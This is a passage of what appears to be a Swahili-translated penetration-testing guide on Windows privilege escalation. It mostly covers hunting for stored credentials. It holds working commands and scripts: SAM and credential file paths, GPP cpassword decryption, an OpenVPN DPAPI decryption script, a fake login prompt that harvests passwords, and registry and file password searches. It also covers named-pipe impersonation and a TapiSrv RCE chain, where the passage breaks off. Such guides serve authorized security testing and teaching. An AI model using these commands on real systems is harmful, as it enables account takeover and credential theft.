Ukipata ingizo lolote ndani ya njia hiyo, huenda likawa ufunguo wa SSH uliohifadhiwa. Huhifadhiwa kwa njia fiche lakini inaweza kusimbuliwa kwa urahisi kwa kutumia [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Maelezo zaidi kuhusu mbinu hii yanapatikana hapa: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Ikiwa huduma ya `ssh-agent` haifanyi kazi na unataka ianze kiotomatiki wakati wa kuwasha kompyuta, endesha:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Inaonekana mbinu hii haifanyi kazi tena. Nilijaribu kuunda funguo za ssh, kuziongeza kwa `ssh-add` na kuingia kwenye mashine kupitia ssh. Sajili HKCU\Software\OpenSSH\Agent\Keys haipo, na procmon haikuonyesha matumizi ya `dpapi.dll` wakati wa uthibitishaji wa ufunguo usiolingana.

### <span class="translation-source-anchor" id="unattended-files"></span>Faili za usanidi wa usakinishaji usiosimamiwa

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Unaweza pia kutafuta faili hizi kwa kutumia **metasploit**: _post/windows/gather/enum_unattend_

Mfano wa maudhui:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Nakala rudufu za SAM na SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Faili za nakala rudufu za Windows Imaging (`.wim`) zinazoweza kusomeka pia zinaweza kuwa na hifadhi za `SAM`, `SECURITY` na `SYSTEM` za nje ya mtandao. Tanguliza saraka za nakala rudufu au picha zinazofikika ndani ya kompyuta, na kagua **majina ya vipengee** katika picha kabla ya kutoa chochote; jina la faili la `.wim` pekee halithibitishi kuwa hifadhi hizo zimefichuliwa, na picha za kawaida za `install.wim`, `boot.wim` na urejeshaji mara nyingi ni vidokezo vya kupotosha. Hisa ya SMB ni njia tofauti ya kufikia na inapaswa kukaguliwa tu ikiwa hisa hiyo iko ndani ya upeo. Tazama [mwongozo wa picha za Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) wa Microsoft na [marejeleo ya faili za hive za sajili](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Vitambulisho vya Wingu

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee Orodha ya Tovuti.xml

Tafuta faili inayoitwa **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Nenosiri la GPP lililohifadhiwa akiba

Hapo awali kulikuwa na kipengele kilichoruhusu kutumwa kwa akaunti maalum za msimamizi wa ndani kwenye kundi la mashine kupitia Mapendeleo ya Sera ya Kikundi (GPP). Hata hivyo, mbinu hii ilikuwa na kasoro kubwa za usalama. Kwanza, Vipengee vya Sera ya Kikundi (GPOs), vilivyohifadhiwa kama faili za XML katika SYSVOL, vingeweza kufikiwa na mtumiaji yeyote wa kikoa. Pili, manenosiri ndani ya GPP hizi, yaliyosimbwa kwa AES256 kwa kutumia ufunguo chaguomsingi uliowekwa wazi kwa umma, yangeweza kusimbuliwa na mtumiaji yeyote aliyethibitishwa. Hili lilileta hatari kubwa, kwani lingeweza kuwawezesha watumiaji kupata mamlaka ya juu.

Ili kupunguza hatari hii, kazi ilibuniwa ya kutafuta faili za GPP zilizohifadhiwa akiba kwenye kompyuta za ndani zenye sehemu ya "cpassword" isiyo tupu. Faili kama hiyo ikipatikana, kazi hiyo husimbua nenosiri na kurejesha kipengee maalum cha PowerShell. Kipengee hiki kina maelezo kuhusu GPP na eneo la faili, hivyo kusaidia kutambua na kurekebisha udhaifu huu wa usalama.

Tafuta faili hizi katika `C:\ProgramData\Microsoft\Group Policy\history` au katika _**C:\Documents na Settings\All Users\Application Data\Microsoft\Group Policy\history** (kabla ya W Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Kusimbua cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Kutumia crackmapexec kupata manenosiri:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Usanidi wa Wavuti wa IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Mfano wa web.config yenye vitambulisho:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Nakala za chelezo katika mzizi wa wavuti wa IIS

Nakala ya zamani ya ZIP ya chelezo iliyowekwa moja kwa moja kwenye mzizi wa wavuti unaohudumiwa inaweza kufichua faili za usanidi za awali na vitambulisho vinavyoweza kutumika tena. Angalia njia halisi iliyosanidiwa ya tovuti na ikiwa nakala hiyo ya chelezo inaweza kufikiwa kupitia HTTP kabla ya kuichukulia kuwa imefichuliwa. Njia chaguomsingi ya `C:\inetpub\wwwroot` ni eneo linalowezekana tu. Orodha fupi ya ndani inaweza kuonyesha majina na ukubwa bila kufungua nakala za chelezo:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Jina la nakala ya chelezo halithibitishi kwamba ina siri au kwamba kitambulisho kilichopatikana kina mamlaka ya juu.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Vitambulisho vya OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Kumbukumbu

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Omba kitambulisho cha kuingia

Unaweza **kumwomba mtumiaji aweke kitambulisho chake cha kuingia au hata kitambulisho cha mtumiaji mwingine** wakati wowote ikiwa unafikiri anaweza kukijua (kumbuka kwamba **kumuomba** mteja moja kwa moja **kitambulisho cha kuingia** ni **hatari sana**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Majina ya faili yanayoweza kuwa na kitambulisho cha kuingia**

Faili zinazojulikana ambazo wakati fulani zilikuwa na **manenosiri** katika **maandishi yasiyosimbwa** au **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Toleo la orodha ya majina ya faili lisilo na kiendelezi cha Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Kwa kawaida hifadhidata za Password Safe v3 hutumia kiendelezi cha `.psafe3`. Chukulia jina la faili linalolingana kama kidokezo cha uwepo wa hifadhi fiche; uwepo wake hauthibitishi kwamba unaweza kuisoma, kuifungua au kutumia kitambulisho chochote kilichohifadhiwa. Unapokagua mahali faili kama hizo zimehifadhiwa, kagua wasifu wa watumiaji unaoweza kufikia na maeneo ya msingi ya kushiriki faili yaliyosanidiwa.

Faili ya KeePass `.kdbx` inayosomeka vilevile ni kidokezo tu cha hifadhi fiche. Ili kuifungua, unahitaji nenosiri kuu halisi na faili yoyote ya ufunguo au vipengele vya akaunti vilivyosaniwa. Ikiwa ukaguzi ulioidhinishwa utapata jozi ya heshi ya LM:NT katika ingizo, thibitisha akaunti iliyotajwa na kama heshi ya NT ni ya sasa na inakubaliwa na huduma ya NTLM ya lengwa kabla ya kufikiria kutumia [pass-the-hash](../ntlm/README.md#pass-the-hash). Ingizo katika hifadhi halitoi haki za Msimamizi au SYSTEM lenyewe; ufikiaji wa huduma ya mbali, haki za akaunti na hatua yoyote tofauti ya kutekeleza huduma lazima pia viwepo. Orodha ya mali inapaswa kuripoti njia ya hifadhi na kama inaweza kusomwa, wala si kuchapisha hifadhidata au kitambulisho kilichohifadhiwa.

Tafuta faili zote zilizopendekezwa:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Toleo la amri ya utafutaji lisilo na kiendelezi cha Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Kitambulisho katika RecycleBin

Unapaswa pia kuangalia Bin ili kutafuta kitambulisho ndani yake

Kagua maingizo ya Recycle Bin unayoweza kufikia ili kutafuta nakala rudufu na kumbukumbu za usanidi zilizofutwa, pamoja na faili ambazo majina yake yanataja wazi kitambulisho. Nakala rudufu muhimu ya `.7z`, `.zip` au `.rar` inaweza kuwa na umri wa miezi kadhaa na kuwa na jina la kawaida. Windows huhifadhi njia ya awali na muda wa kufutwa katika rekodi ya `$I`, na faili iliyofutwa kama ingizo lake jozi la `$R`; kagua metadata na ruhusa za sasa za utambulisho wa sasa za kusoma kabla ya kufungua kumbukumbu. Kinachoonekana hutegemea hifadhi ya data, SID ya mtumiaji na ruhusa za faili, kwa hiyo orodha tupu haithibitishi kwamba hakuna nakala rudufu inayoweza kurejeshwa. Chukulia jina la kumbukumbu kama kitu kinachofaa kukaguliwa, si uthibitisho kwamba lina siri halali.

Faili ya `.pfx` iliyofutwa ambayo unaweza kuifikia pia inaweza kuwa kidokezo cha **kusaini msimbo** . Ikiwa ina ufunguo binafsi unaoweza kufikiwa, ufunguo huo unaweza kusaini hati ya PowerShell iliyobadilishwa; [PowerShell inahitaji cheti cha kusaini msimbo chenye ufunguo binafsi](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), na [kanuni za wachapishaji za AppLocker hutathmini utambulisho wa mtia saini na upeo wa kanuni](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Utekelezaji kati ya akaunti tofauti unahitaji utambulisho wa sasa uweze kurekebisha hati husika, kanuni inayotumika ikubali sahihi itakayopatikana kwa hati na akaunti lengwa, na kazi iliyoratibiwa au mtumiaji mwingine mwenye mapendeleo ya juu zaidi aiendeshe kwa kweli. Jina la faili la `.pfx`, mada ya cheti, au hati inayoweza kuandikwa pekee havithibitishi mnyororo huo. Kagua metadata, ACL, sera na amri iliyoratibiwa kabla ya kufungua nyenzo za ufunguo binafsi au kuanzisha kazi hiyo.

Pia kagua hifadhidata zinazoweza kufikiwa za profaili za programu za kutuma ujumbe, madokezo na faili zilizopokelewa ili kupata vidokezo vya kitambulisho. Nakala ya urejeshaji ya BitLocker inaweza kuhifadhiwa kama HTML au TXT, wakati mwingine ndani ya kumbukumbu ya chelezo yenye jina. Nyenzo hizo zinaweza kutoa ufikiaji wa ujazo tofauti wa data uliosimbwa kwa njia fiche ulio na nakala za zamani; kagua ujazo na kumbukumbu hiyo ikiwa tu umeidhinishwa kufanya hivyo. Ikiwa nakala ya chelezo ina `NTDS.dit`, urejeshaji wa nje ya mtandao wa vitambulisho vya kikoa pia unahitaji hive ya `SYSTEM` inayolingana, kama ilivyoelezwa katika [mchakato wa chelezo na vikundi vyenye mapendeleo](../active-directory-methodology/privileged-groups-and-token-privileges.md). Majina ya faili na ujazo uliofungwa pekee havithibitishi kuwa kuna ufunguo wa urejeshaji unaoweza kutumika au nakala ya chelezo ya kikoa.

Ili **kurejesha manenosiri** yaliyohifadhiwa na programu kadhaa unaweza kutumia: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Ndani ya sajili

**Funguo nyingine za sajili zinazoweza kuwa na vitambulisho**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Toa funguo za OpenSSH kutoka kwenye sajili.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Historia ya vivinjari

Unapaswa kutafuta hifadhidata ambamo manenosiri ya **Chrome au Firefox** huhifadhiwa.\
Unapaswa kutafuta hifadhidata ambamo manenosiri ya **Chrome, Edge au Firefox** huhifadhiwa.\
Pia kagua historia, alamisho na vipendwa vya vivinjari, kwani huenda **manenosiri yakawa** yamehifadhiwa humo.

Kwa profaili ya kawaida ya **Default** ya Edge ya mtumiaji wa sasa, `Login Data` iko chini ya `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, ilhali `Local State` iko kwenye saraka yake mama ya `User Data`. [Microsoft inaeleza eneo chaguomsingi la profaili](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); profaili nyingine au sera ya `UserDataDir` inaweza kuihamisha. Kuwepo kwa faili ni kidokezo tu cha hifadhi ya vitambulisho: thibitisha kuwa faili zinaweza kusomeka, muktadha wa DPAPI wa mtumiaji husika au nyenzo nyingine za ufunguo zilizoidhinishwa, na kama akaunti iliyo na taarifa ya kuingia iliyohifadhiwa ina mapendeleo ya juu zaidi. Kuhesabu njia pekee hakuhitaji kufungua hifadhidata wala kuchapisha manenosiri yaliyofichuliwa.

Kwa Firefox, [Mozilla inaeleza](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) kuwa `key4.db` na `logins.json` za profaili ni faili zinazooana za ufunguo na taarifa za kuingia zilizosimbwa kwa njia fiche. Kuwepo kwake ni kidokezo tu: hakikisha faili zote mbili zinaweza kusomeka, kama kuna maingizo yaliyohifadhiwa, na kama Nenosiri Kuu linalinda ufunguo kabla ya kuhitimisha kuwa vitambulisho vinaweza kutumika. Ikiwa kitambulisho kilichopatikana ni cha akaunti ya kikoa, kagua kando haki za udhibiti wa kikundi zinazotumika za akaunti hiyo na [haki za kikundi za kusoma au kusimbua nenosiri la LAPS](../active-directory-methodology/laps.md); mabaki ya kivinjari pekee hayathibitishi njia ya kupata ufikiaji wa msimamizi.

Zana za kutoa manenosiri kutoka kwenye vivinjari:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Kubadilisha DLL za COM**

**Component Object Model (COM)** ni teknolojia iliyojengwa ndani ya mfumo wa uendeshaji wa Windows inayowezesha **mawasiliano** kati ya vipengele vya programu vilivyoandikwa kwa lugha tofauti. Kila kipengele cha COM **hutambuliwa kupitia kitambulisho cha darasa (CLSID)** , na kila kipengele hutoa utendakazi kupitia kiolesura kimoja au zaidi, vinavyotambuliwa kupitia vitambulisho vya kiolesura (IID).

Madarasa na violesura vya COM hufafanuliwa kwenye sajili chini ya **HKEY\CLASSES\ROOT\CLSID** na **HKEY\CLASSES\ROOT\Interface** mtawalia. Sajili hii huundwa kwa kuunganisha **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Ndani ya CLSID za sajili hii unaweza kupata sajili yake tanzu ya **InProcServer32** , iliyo na **thamani chaguomsingi** inayoelekeza kwenye **DLL** na thamani inayoitwa **ThreadingModel** , ambayo inaweza kuwa **Apartment** (nyuzi moja), **Free** (nyuzi nyingi), **Both** (nyuzi moja au nyingi) au **Neutral** (isiyofungamana na nyuzi).

![Historia ya vivinjari - Kubadilisha DLL za COM: Ndani ya CLSID za sajili hii unaweza kupata sajili yake tanzu ya InProcServer32, iliyo na thamani chaguomsingi inayoelekeza kwenye DLL na thamani...](<../../images/image (729).png>)

Kimsingi, ukiweza **kubadilisha DLL zozote** zitakazoendeshwa, unaweza **kupandisha marupurupu** ikiwa DLL hiyo itaendeshwa na mtumiaji mwingine.

Ili kujifunza jinsi washambuliaji wanavyotumia utekaji wa COM kama njia ya kudumisha ufikiaji, angalia:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Tafuta manenosiri ya jumla kwenye faili na sajili**

**Tafuta yaliyomo kwenye faili**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Tafuta faili kwa jina maalum**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Tafuta majina ya funguo na manenosiri kwenye sajili**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Zana za kutafuta manenosiri

[**Programu-jalizi ya MSF-Credentials**](https://github.com/carlospolop/MSF-Credentials) **ni programu-jalizi ya msf** Nimeunda programu-jalizi hii ili **kuendesha kiotomatiki kila moduli ya POST ya Metasploit inayotafuta vitambulisho** kwenye mashine ya mwathiriwa.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) hutafuta kiotomatiki faili zote zilizo na manenosiri yaliyotajwa kwenye ukurasa huu.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) ni zana nyingine bora ya kutoa manenosiri kwenye mfumo.

Zana ya [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) hutafuta **vipindi**, **majina ya watumiaji** na **manenosiri** ya zana kadhaa zinazohifadhi data hii kama maandishi yasiyosimbwa (PuTTY, WinSCP, FileZilla, SuperPuTTY na RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Vidhibiti vilivyovuja

Fikiria kwamba **mchakato unaoendeshwa kama SYSTEM ufungue mchakato mpya** (`OpenProcess()`) kwa **ufikiaji kamili**. Mchakato huohuo **pia uunde mchakato mpya** (`CreateProcess()`) **wenye ruhusa za chini lakini ukirithi vipini vyote vilivyo wazi vya mchakato mkuu**.\
Kisha, ikiwa una **ufikiaji kamili wa mchakato wenye ruhusa za chini**, unaweza kuchukua **kipini kilicho wazi cha mchakato wenye ruhusa za juu ulioundwa** kwa kutumia `OpenProcess()` na **kuingiza shellcode**.\
[Soma mfano huu ili upate maelezo zaidi kuhusu **jinsi ya kugundua na kutumia udhaifu huu**.](leaked-handle-exploitation.md)\
[Soma **chapisho hili lingine kwa maelezo kamili zaidi kuhusu jinsi ya kupima na kutumia vibaya vipini zaidi vya michakato na nyuzi vinavyorithiwa vyenye viwango tofauti vya ruhusa (si ufikiaji kamili pekee)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Kuiga Utambulisho wa Mteja wa Named Pipe

Sehemu za kumbukumbu zinazoshirikiwa, zinazoitwa **mabomba**, huwezesha mawasiliano na uhamishaji wa data kati ya michakato.

Windows ina kipengele kinachoitwa **Named Pipes**, kinachowezesha michakato isiyohusiana kushiriki data, hata kupitia mitandao tofauti. Hii inafanana na usanifu wa mteja/seva, ambapo majukumu hufafanuliwa kama **seva ya named pipe** na **mteja wa named pipe**.

Mteja **anapotuma** data kupitia bomba, **seva** iliyoweka bomba hilo inaweza **kujifanya kuwa** **mteja**, ikiwa ina haki zinazohitajika za **SeImpersonate** . Kutambua **mchakato wenye ruhusa za juu** unaowasiliana kupitia bomba unaloweza kuiga kunatoa fursa ya **kupata ruhusa za juu zaidi** kwa kuchukua utambulisho wa mchakato huo mara tu unapoingiliana na bomba uliloweka. Kwa maelekezo ya kutekeleza shambulio kama hilo, miongozo yenye manufaa inapatikana [**hapa**](named-pipe-client-impersonation.md) na [**hapa**](#from-high-integrity-to-system).

Pia, zana ifuatayo hukuwezesha **kukatiza mawasiliano ya named pipe kwa kutumia zana kama burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **na zana hii hukuwezesha kuorodhesha na kuona mabomba yote ili kupata njia za kuongeza ruhusa** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Uandishi wa DWORD wa mbali kwenye tapsrv ya Telephony hadi RCE

Huduma ya Telephony (TapiSrv) inapokuwa katika hali ya seva hufichua `\\pipe\\tapsrv` (MS-TRP). Mteja wa mbali aliyeidhinishwa anaweza kutumia vibaya njia ya matukio yasawazishwayo inayotegemea mailslot ili kubadilisha `ClientAttach` kuwa **uandishi wa baiti 4** wa kiholela kwenye faili yoyote iliyopo ambayo `NETWORK SERVICE` inaweza kuiandikia, kisha kupata haki za msimamizi wa Telephony na kupakia DLL yoyote kama huduma. Mchakato kamili:

- `ClientAttach` huku `pszDomainUser` ikiwa imewekwa kuwa njia iliyopo inayoweza kuandikika → huduma huifungua kupitia `CreateFileW(..., OPEN_EXISTING)` na kuitumia kuandika matukio yasawazishwayo.
